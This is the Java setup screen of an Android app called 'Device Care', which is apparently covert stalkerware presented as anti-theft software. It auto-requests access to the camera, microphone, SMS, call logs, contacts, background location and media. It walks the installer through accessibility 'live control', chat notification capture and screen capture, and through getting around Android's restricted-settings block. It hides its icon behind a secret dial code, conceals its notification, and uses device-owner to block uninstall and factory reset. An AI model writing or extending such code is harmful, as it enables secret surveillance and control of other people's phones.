package com.devicecare.app;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.app.AppOpsManager;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.os.Process;
import android.os.UserManager;
import android.provider.Settings;
import android.text.TextUtils;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.util.ArrayList;
import java.util.List;

/**
 * Setup screen. Open from the "Device Care" app icon after install (or dial
 * *#*#4726#*#* once the app has been started). The launcher icon can be hidden
 * from inside the app for stealth mode.
 */
public class MainActivity extends Activity {
    private static final int REQ_FG_PERMS = 1001;
    private static final int REQ_BG_LOCATION = 1002;
    private static final int REQ_SCREEN_CAPTURE = 1003;

    private static final int COLOR_BG = Color.parseColor("#0b1020");
    private static final int COLOR_CARD = Color.parseColor("#121a2e");
    private static final int COLOR_BORDER = Color.parseColor("#1d2942");
    private static final int COLOR_TEXT = Color.parseColor("#f8fafc");
    private static final int COLOR_MUTED = Color.parseColor("#8b95b0");
    private static final int COLOR_SUB = Color.parseColor("#c7d2e8");
    private static final int COLOR_GREEN = Color.parseColor("#10b981");
    private static final int COLOR_AMBER = Color.parseColor("#f59e0b");
    private static final int COLOR_RED = Color.parseColor("#f43f5e");
    private static final int COLOR_PRIMARY = Color.parseColor("#6366f1");

    private TextView tvReg, tvDeviceId, tvService, tvOwner, tvAdmin, tvScreen, tvAccessibility, tvUsage, tvBatteryOpt, tvOverlay, tvLastError, tvPerms, tvIcon, tvNotification, tvNotifAccess;
    private TextView tvRestricted;
    private Button btnHideIcon;
    private boolean autoRequestDone = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        buildUi();
        applyOwnerRestrictions();
        WatchdogReceiver.schedule(this);
        TrackerService.start(this);
        refreshUi();

        // A remote self-uninstall opens this screen so the system uninstall
        // prompt can be shown from an Activity context.
        if (getIntent() != null && getIntent().getBooleanExtra("dc_uninstall", false)) {
            getIntent().removeExtra("dc_uninstall");
            findViewById(android.R.id.content).postDelayed(this::openSystemUninstall, 900L);
        }

        // Ask for runtime permissions automatically on first open so the app
        // can connect and run remote commands without extra taps.
        if (savedInstanceState == null) {
            findViewById(android.R.id.content).postDelayed(() -> {
                if (autoRequestDone || isFinishing()) {
                    return;
                }
                autoRequestDone = true;
                boolean missingFg = false;
                for (String p : foregroundRuntimePermissions()) {
                    if (!PermissionHelper.granted(this, p)) {
                        missingFg = true;
                        break;
                    }
                }
                boolean missingBg = Build.VERSION.SDK_INT >= 29
                        && PermissionHelper.hasLocation(this)
                        && !PermissionHelper.hasBackgroundLocation(this);
                if (missingFg || missingBg) {
                    requestAllPermissions();
                }
            }, 700L);
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        applyOwnerRestrictions();
        refreshUi();
    }

    /** Opens the system uninstall confirmation for this app, from an Activity context. */
    private void openSystemUninstall() {
        try {
            android.content.Intent del = new android.content.Intent(android.content.Intent.ACTION_DELETE);
            del.setData(android.net.Uri.parse("package:" + getPackageName()));
            startActivity(del);
        } catch (Throwable ignored) {
        }
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    private LinearLayout card() {
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(COLOR_CARD);
        bg.setCornerRadius(dp(14));
        bg.setStroke(dp(1), COLOR_BORDER);
        c.setBackground(bg);
        c.setPadding(dp(16), dp(14), dp(16), dp(14));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(12);
        c.setLayoutParams(lp);
        return c;
    }

    private void addCardTitle(LinearLayout parent, String title) {
        TextView t = new TextView(this);
        t.setText(title);
        t.setTextColor(COLOR_TEXT);
        t.setTextSize(15);
        t.setTypeface(null, Typeface.BOLD);
        t.setPadding(0, 0, 0, dp(8));
        parent.addView(t);
    }

    private TextView addRow(LinearLayout parent, String label) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setPadding(0, dp(4), 0, dp(4));

        TextView l = new TextView(this);
        l.setText(label);
        l.setTextColor(COLOR_MUTED);
        l.setTextSize(13);
        LinearLayout.LayoutParams lp1 = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        row.addView(l, lp1);

        TextView v = new TextView(this);
        v.setText("—");
        v.setTextColor(COLOR_TEXT);
        v.setTextSize(13);
        v.setGravity(Gravity.END);
        LinearLayout.LayoutParams lp2 = new LinearLayout.LayoutParams(0, LinearLayout.LayoutParams.WRAP_CONTENT, 1.5f);
        row.addView(v, lp2);

        parent.addView(row);
        return v;
    }

    private Button button(String text, int color, View.OnClickListener listener) {
        Button b = new Button(this);
        b.setText(text);
        b.setAllCaps(false);
        b.setTextColor(Color.WHITE);
        b.setTextSize(14);
        b.setTypeface(null, Typeface.BOLD);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(color);
        bg.setCornerRadius(dp(10));
        b.setBackground(bg);
        b.setPadding(dp(14), dp(10), dp(14), dp(10));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        b.setLayoutParams(lp);
        b.setOnClickListener(listener);
        return b;
    }

    private void buildUi() {
        ScrollView sv = new ScrollView(this);
        sv.setBackgroundColor(COLOR_BG);
        sv.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(18), dp(26), dp(18), dp(34));
        sv.addView(root);

        TextView title = new TextView(this);
        title.setText("Device Care");
        title.setTextSize(26);
        title.setTextColor(COLOR_TEXT);
        title.setTypeface(null, Typeface.BOLD);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText("Hidden device management & anti-theft service");
        sub.setTextColor(COLOR_MUTED);
        sub.setTextSize(13);
        sub.setPadding(0, dp(2), 0, dp(16));
        root.addView(sub);

        // ---- Status card ----
        LinearLayout statusCard = card();
        addCardTitle(statusCard, "Status");
        tvReg = addRow(statusCard, "Registration");
        tvDeviceId = addRow(statusCard, "Device ID");
        tvService = addRow(statusCard, "Service");
        tvOwner = addRow(statusCard, "Device Owner");
        tvAdmin = addRow(statusCard, "Device Admin");
        tvScreen = addRow(statusCard, "Screen Capture");
        tvAccessibility = addRow(statusCard, "Accessibility (Live Control)");
        tvRestricted = addRow(statusCard, "Restricted Settings");
        tvUsage = addRow(statusCard, "Usage Access (Apps)");
        tvBatteryOpt = addRow(statusCard, "Battery Optimization");
        tvOverlay = addRow(statusCard, "Overlay Permission");
        tvIcon = addRow(statusCard, "Launcher Icon");
        tvNotification = addRow(statusCard, "Service Notification");
        tvNotifAccess = addRow(statusCard, "Notification Access (Chats)");
        tvLastError = addRow(statusCard, "Last Error");
        root.addView(statusCard);

        // ---- Permissions card ----
        LinearLayout permCard = card();
        addCardTitle(permCard, "Permissions");
        tvPerms = new TextView(this);
        tvPerms.setTextColor(COLOR_SUB);
        tvPerms.setTextSize(13);
        tvPerms.setLineSpacing(0, 1.25f);
        permCard.addView(tvPerms);
        permCard.addView(button("Grant All Permissions", COLOR_PRIMARY, v -> requestAllPermissions()));
        root.addView(permCard);

        // ---- Actions card ----
        LinearLayout actCard = card();
        addCardTitle(actCard, "Setup & Controls");
        actCard.addView(button("Enable Device Admin", Color.parseColor("#1f2a44"), v -> enableDeviceAdmin()));
        actCard.addView(button("Enable Accessibility (Live Control)", Color.parseColor("#1f2a44"), v -> openAccessibilitySettings()));
        actCard.addView(button("Fix Restricted Setting (Allow Accessibility)", COLOR_AMBER, v -> showRestrictedFixDialog()));
        actCard.addView(button("Usage Access (App Activity)", Color.parseColor("#1f2a44"), v -> openUsageAccessSettings()));
        actCard.addView(button("Hide Service Notification (Settings)", Color.parseColor("#1f2a44"), v -> openNotificationSettings()));
        actCard.addView(button("Enable Notification Access (Chats)", Color.parseColor("#1f2a44"), v -> openNotificationListenerSettings()));
        actCard.addView(button("Enable Screen Capture (optional fallback)", Color.parseColor("#1f2a44"), v -> requestScreenCapture()));
        actCard.addView(button("Battery Optimization: Unrestricted", Color.parseColor("#1f2a44"), v -> openBatterySettings()));
        actCard.addView(button("Allow Display Over Other Apps", Color.parseColor("#1f2a44"), v -> openOverlaySettings()));
        actCard.addView(button("Start / Restart Service", Color.parseColor("#1f2a44"), v -> {
            TrackerService.start(this);
            toast("Service started");
            refreshUi();
        }));
        btnHideIcon = button("Hide Launcher Icon (Stealth Mode)", Color.parseColor("#1f2a44"), v -> toggleLauncherIcon());
        actCard.addView(btnHideIcon);
        actCard.addView(button("Register Now", COLOR_GREEN, v -> registerNow()));
        root.addView(actCard);

        // ---- Device Owner card ----
        LinearLayout ownerCard = card();
        addCardTitle(ownerCard, "Device Owner (Uninstall Protection)");
        TextView ownerInfo = new TextView(this);
        ownerInfo.setText("To block uninstall and factory reset from Settings, connect USB debugging and run:\n\n"
                + "adb shell dpm set-device-owner com.devicecare.app/.TrackerAdminReceiver\n\n"
                + "Device Owner can only be set on a phone with no accounts added. After it is set, uninstall is blocked and the remote Wipe command still works.");
        ownerInfo.setTextColor(COLOR_SUB);
        ownerInfo.setTextSize(13);
        ownerInfo.setLineSpacing(0, 1.25f);
        ownerInfo.setTextIsSelectable(true);
        ownerCard.addView(ownerInfo);
        root.addView(ownerCard);

        // ---- Hidden access card ----
        LinearLayout infoCard = card();
        addCardTitle(infoCard, "Hidden Access");
        TextView hiddenInfo = new TextView(this);
        hiddenInfo.setText("After install, open this screen from the \"Device Care\" app icon in your app drawer.\n\n"
                + "Once setup is complete, tap \"Hide Launcher Icon (Stealth Mode)\" to remove the icon from the app drawer and recents. To reopen later, dial *#*#4726#*#* in the Phone app.\n\n"
                + "If the dial code does not work with your phone dialer, reconnect USB and run:\n"
                + "adb shell am start -n com.devicecare.app/.MainActivity");
        hiddenInfo.setTextColor(COLOR_SUB);
        hiddenInfo.setTextSize(13);
        hiddenInfo.setLineSpacing(0, 1.25f);
        hiddenInfo.setTextIsSelectable(true);
        infoCard.addView(hiddenInfo);
        root.addView(infoCard);

        setContentView(sv);
    }

    private List<String> foregroundRuntimePermissions() {
        List<String> list = new ArrayList<>();
        list.add(Manifest.permission.ACCESS_FINE_LOCATION);
        list.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        list.add(Manifest.permission.CAMERA);
        list.add(Manifest.permission.RECORD_AUDIO);
        list.add(Manifest.permission.READ_PHONE_STATE);
        list.add(Manifest.permission.READ_PHONE_NUMBERS);
        list.add(Manifest.permission.READ_SMS);
        list.add(Manifest.permission.READ_CALL_LOG);
        list.add(Manifest.permission.READ_CONTACTS);
        list.add(Manifest.permission.READ_CALENDAR);
        if (Build.VERSION.SDK_INT >= 33) {
            list.add(Manifest.permission.READ_MEDIA_IMAGES);
            list.add(Manifest.permission.READ_MEDIA_VIDEO);
            list.add(Manifest.permission.READ_MEDIA_AUDIO);
        } else {
            list.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            if (Build.VERSION.SDK_INT <= 28) {
                list.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
            }
        }
        return list;
    }

    private void refreshUi() {
        if (tvReg == null) {
            return;
        }
        boolean reg = Prefs.isRegistered(this);
        tvReg.setText(reg ? "Registered" : "Not registered (auto-retries)");
        tvReg.setTextColor(reg ? COLOR_GREEN : COLOR_AMBER);

        int id = Prefs.getDeviceId(this);
        tvDeviceId.setText(id > 0 ? "#" + id : "—");

        boolean svc = TrackerService.isRunning();
        tvService.setText(svc ? "Running" : "Stopped");
        tvService.setTextColor(svc ? COLOR_GREEN : COLOR_RED);

        boolean owner = DeviceInfoHelper.isDeviceOwner(this);
        tvOwner.setText(owner ? "Yes (uninstall blocked)" : "No");
        tvOwner.setTextColor(owner ? COLOR_GREEN : COLOR_MUTED);

        boolean admin = DeviceInfoHelper.isAdminActive(this);
        tvAdmin.setText(admin ? "Active" : "Inactive");
        tvAdmin.setTextColor(admin ? COLOR_GREEN : COLOR_AMBER);

        boolean accEnabled = TrackerAccessibilityService.isEnabled();
        boolean screen = ScreenCaptureHelper.hasConsent() || accEnabled;
        tvScreen.setText(screen ? (accEnabled ? "Ready (Accessibility)" : "Ready (next capture)") : "Not granted");
        tvScreen.setTextColor(screen ? COLOR_GREEN : COLOR_MUTED);

        tvAccessibility.setText(accEnabled ? "Enabled" : "Not enabled");
        tvAccessibility.setTextColor(accEnabled ? COLOR_GREEN : COLOR_AMBER);

        if (tvRestricted != null) {
            if (Build.VERSION.SDK_INT < 33) {
                tvRestricted.setText("Not needed");
                tvRestricted.setTextColor(COLOR_MUTED);
            } else if (isRestrictedSettingsBlocked()) {
                tvRestricted.setText("Blocked (tap Fix)");
                tvRestricted.setTextColor(COLOR_AMBER);
            } else {
                tvRestricted.setText("Allowed");
                tvRestricted.setTextColor(COLOR_GREEN);
            }
        }

        boolean usage = DataCollector.hasUsageAccess(this);
        tvUsage.setText(usage ? "Allowed" : "Not allowed");
        tvUsage.setTextColor(usage ? COLOR_GREEN : COLOR_AMBER);

        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        boolean bat = pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
        tvBatteryOpt.setText(bat ? "Unrestricted" : "Optimized (may delay)");
        tvBatteryOpt.setTextColor(bat ? COLOR_GREEN : COLOR_AMBER);

        boolean overlay = PermissionHelper.canDrawOverlays(this);
        tvOverlay.setText(overlay ? "Allowed" : "Not allowed");
        tvOverlay.setTextColor(overlay ? COLOR_GREEN : COLOR_MUTED);

        boolean iconOn = isLauncherIconEnabled();
        tvIcon.setText(iconOn ? "Visible" : "Hidden (stealth)");
        tvIcon.setTextColor(iconOn ? COLOR_AMBER : COLOR_GREEN);
        if (btnHideIcon != null) {
            btnHideIcon.setText(iconOn ? "Hide Launcher Icon (Stealth Mode)" : "Show Launcher Icon");
        }

        boolean notifHidden = false;
        boolean notifMin = false;
        try {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) {
                if (!nm.areNotificationsEnabled()) {
                    notifHidden = true;
                } else {
                    NotificationChannel ch = nm.getNotificationChannel(TrackerConfig.CHANNEL_ID);
                    if (ch != null) {
                        int imp = ch.getImportance();
                        if (imp == NotificationManager.IMPORTANCE_NONE) {
                            notifHidden = true;
                        } else if (imp <= NotificationManager.IMPORTANCE_MIN) {
                            notifMin = true;
                        }
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        if (notifHidden) {
            tvNotification.setText("Hidden (notifications off)");
            tvNotification.setTextColor(COLOR_GREEN);
        } else if (notifMin) {
            tvNotification.setText("Minimized (not in status bar)");
            tvNotification.setTextColor(COLOR_GREEN);
        } else {
            tvNotification.setText("Visible (tap Hide Service Notification)");
            tvNotification.setTextColor(COLOR_AMBER);
        }

        boolean notifAccess = TrackerNotificationListener.isConnected() || isNotificationListenerEnabled();
        tvNotifAccess.setText(notifAccess ? "Enabled" : "Not enabled");
        tvNotifAccess.setTextColor(notifAccess ? COLOR_GREEN : COLOR_AMBER);

        String err = Prefs.getLastError(this);
        tvLastError.setText(err == null || err.isEmpty() ? "—" : err);
        tvLastError.setTextColor(err == null || err.isEmpty() ? COLOR_MUTED : COLOR_RED);

        List<String> all = foregroundRuntimePermissions();
        List<String> missing = new ArrayList<>();
        for (String p : all) {
            if (!PermissionHelper.granted(this, p)) {
                missing.add(p.replace("android.permission.", ""));
            }
        }
        StringBuilder sb = new StringBuilder();
        sb.append("Granted: ").append(all.size() - missing.size()).append(" / ").append(all.size());
        if (Build.VERSION.SDK_INT >= 29) {
            sb.append(PermissionHelper.hasBackgroundLocation(this)
                    ? " · Background location: Yes"
                    : " · Background location: No");
        }
        if (!missing.isEmpty()) {
            sb.append("\nPending: ").append(TextUtils.join(", ", missing));
        }
        tvPerms.setText(sb.toString());
    }

    private void requestAllPermissions() {
        List<String> missing = new ArrayList<>();
        for (String p : foregroundRuntimePermissions()) {
            if (!PermissionHelper.granted(this, p)) {
                missing.add(p);
            }
        }
        if (!missing.isEmpty()) {
            requestPermissions(missing.toArray(new String[0]), REQ_FG_PERMS);
            return;
        }
        if (Build.VERSION.SDK_INT >= 29 && !PermissionHelper.hasBackgroundLocation(this)) {
            requestPermissions(new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, REQ_BG_LOCATION);
            return;
        }
        toast("All permissions already granted");
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQ_FG_PERMS) {
            if (Build.VERSION.SDK_INT >= 29
                    && PermissionHelper.hasLocation(this)
                    && !PermissionHelper.hasBackgroundLocation(this)) {
                requestPermissions(new String[]{Manifest.permission.ACCESS_BACKGROUND_LOCATION}, REQ_BG_LOCATION);
            }
        }
        refreshUi();
        TrackerService.start(this);
    }

    private boolean isLauncherIconEnabled() {
        try {
            int state = getPackageManager().getComponentEnabledSetting(
                    new ComponentName(this, "com.devicecare.app.LauncherEntry"));
            return state == PackageManager.COMPONENT_ENABLED_STATE_DEFAULT
                    || state == PackageManager.COMPONENT_ENABLED_STATE_ENABLED;
        } catch (Throwable t) {
            return true;
        }
    }

    private void toggleLauncherIcon() {
        boolean currentlyEnabled = isLauncherIconEnabled();
        try {
            PackageManager pm = getPackageManager();
            ComponentName alias = new ComponentName(this, "com.devicecare.app.LauncherEntry");
            if (currentlyEnabled) {
                pm.setComponentEnabledSetting(alias,
                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                        PackageManager.DONT_KILL_APP);
                toast("Launcher icon hidden. Reopen later with *#*#4726#*#*");
            } else {
                pm.setComponentEnabledSetting(alias,
                        PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                        PackageManager.DONT_KILL_APP);
                toast("Launcher icon shown");
            }
        } catch (Throwable t) {
            toast("Could not change launcher icon: " + t.getMessage());
        }
        refreshUi();
    }

    private void enableDeviceAdmin() {
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, TrackerAdminReceiver.class);
        if (dpm != null && dpm.isAdminActive(admin)) {
            toast("Device Admin is already active");
            return;
        }
        try {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Allow Device Care to lock and wipe this phone remotely if it is lost.");
            startActivity(i);
        } catch (Throwable t) {
            toast("Could not open Device Admin screen");
        }
    }

    private void requestScreenCapture() {
        try {
            MediaProjectionManager mpm = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            if (mpm == null) {
                toast("Screen capture not supported on this device");
                return;
            }
            startActivityForResult(mpm.createScreenCaptureIntent(), REQ_SCREEN_CAPTURE);
        } catch (Throwable t) {
            toast("Could not request screen capture");
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_SCREEN_CAPTURE) {
            if (resultCode == RESULT_OK && data != null) {
                ScreenCaptureHelper.setConsent(resultCode, data);
                TrackerService.refreshForegroundTypes(this);
                toast("Screen capture enabled for the next screenshot command");
            } else {
                toast("Screen capture permission cancelled");
            }
            refreshUi();
        }
    }

    private void openAccessibilitySettings() {
        try {
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            if (Build.VERSION.SDK_INT >= 33 && isRestrictedSettingsBlocked()) {
                toast("If 'Restricted setting' appears, tap Fix Restricted Setting in the app");
            } else {
                toast("Find Device Care and turn it ON");
            }
        } catch (Throwable t) {
            toast("Could not open Accessibility settings");
        }
    }

    /** Android 13+ blocks Accessibility/Notification access for sideloaded apps until the user allows restricted settings. */
    private boolean isRestrictedSettingsBlocked() {
        if (Build.VERSION.SDK_INT < 33) {
            return false;
        }
        try {
            AppOpsManager aom = (AppOpsManager) getSystemService(Context.APP_OPS_SERVICE);
            if (aom == null) {
                return false;
            }
            int mode = aom.unsafeCheckOpNoThrow("android:access_restricted_settings", Process.myUid(), getPackageName());
            return mode == AppOpsManager.MODE_ERRORED || mode == AppOpsManager.MODE_IGNORED;
        } catch (Throwable t) {
            return false;
        }
    }

    private void showRestrictedFixDialog() {
        try {
            new AlertDialog.Builder(this)
                    .setTitle("Fix Restricted Setting")
                    .setMessage("Android shows 'Restricted setting' for apps installed from unknown sources.\n\n"
                            + "1. Tap 'Open App Info' → three-dot menu (⋮) → 'Allow restricted settings' → Confirm.\n"
                            + "2. Come back and tap 'Enable Accessibility (Live Control)' again.\n\n"
                            + "If the three-dot menu has no 'Allow restricted settings' item, first tap 'Enable Accessibility' once so Android shows the 'Restricted setting' dialog, then repeat step 1.\n\n"
                            + "On MIUI / HyperOS you can also connect USB and run:\n"
                            + "adb shell appops set com.devicecare.app ACCESS_RESTRICTED_SETTINGS allow")
                    .setPositiveButton("Open App Info", (d, w) -> openAppInfo())
                    .setNeutralButton("Open Accessibility", (d, w) -> openAccessibilitySettings())
                    .setNegativeButton("Cancel", null)
                    .show();
        } catch (Throwable t) {
            openAppInfo();
        }
    }

    private void openAppInfo() {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.parse("package:" + getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            toast("Tap ⋮ (top-right) → Allow restricted settings");
        } catch (Throwable t) {
            try {
                startActivity(new Intent(Settings.ACTION_APPLICATION_SETTINGS));
            } catch (Throwable ignored) {
                toast("Could not open App Info");
            }
        }
    }

    private void openUsageAccessSettings() {
        try {
            startActivity(new Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS));
            toast("Find Device Care and allow usage access");
        } catch (Throwable t) {
            toast("Could not open Usage Access settings");
        }
    }

    private void openNotificationSettings() {
        try {
            Intent i;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                i = new Intent(Settings.ACTION_CHANNEL_NOTIFICATION_SETTINGS);
                i.putExtra(Settings.EXTRA_APP_PACKAGE, getPackageName());
                i.putExtra(Settings.EXTRA_CHANNEL_ID, TrackerConfig.CHANNEL_ID);
            } else {
                i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                i.setData(Uri.parse("package:" + getPackageName()));
            }
            startActivity(i);
            toast("Turn off the Device Care channel to hide the service notification");
        } catch (Throwable t) {
            try {
                Intent i = new Intent(Settings.ACTION_APP_NOTIFICATION_SETTINGS);
                i.putExtra(Settings.EXTRA_APP_PACKAGE, getPackageName());
                startActivity(i);
            } catch (Throwable t2) {
                try {
                    Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(i);
                } catch (Throwable ignored) {
                    toast("Could not open notification settings");
                }
            }
        }
    }

    private void openNotificationListenerSettings() {
        try {
            startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
            toast("Find Device Care and allow notification access");
        } catch (Throwable t) {
            toast("Could not open Notification Access settings");
        }
    }

    private boolean isNotificationListenerEnabled() {
        try {
            String enabled = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
            return enabled != null && enabled.contains(getPackageName());
        } catch (Throwable t) {
            return false;
        }
    }

    private void openBatterySettings() {
        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
            toast("Battery optimization already unrestricted");
            return;
        }
        try {
            Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Throwable t) {
            try {
                startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS));
            } catch (Throwable ignored) {
                toast("Could not open battery settings");
            }
        }
    }

    private void openOverlaySettings() {
        if (PermissionHelper.canDrawOverlays(this)) {
            toast("Overlay permission already allowed");
            return;
        }
        try {
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName())));
        } catch (Throwable t) {
            toast("Could not open overlay settings");
        }
    }

    private void registerNow() {
        toast("Registering...");
        new Thread(() -> {
            boolean ok = TrackerApi.ensureRegistered(this, true);
            runOnUiThread(() -> {
                toast(ok ? "Registered successfully" : "Registration failed — check internet");
                refreshUi();
            });
        }, "dc-register").start();
    }

    private void applyOwnerRestrictions() {
        if (!DeviceInfoHelper.isDeviceOwner(this)) {
            return;
        }
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, TrackerAdminReceiver.class);
            if (dpm != null) {
                dpm.setUninstallBlocked(admin, getPackageName(), true);
                dpm.addUserRestriction(admin, UserManager.DISALLOW_FACTORY_RESET);
            }
        } catch (Throwable ignored) {
        }
    }

    private void toast(String msg) {
        Toast.makeText(this, msg, Toast.LENGTH_SHORT).show();
    }
}
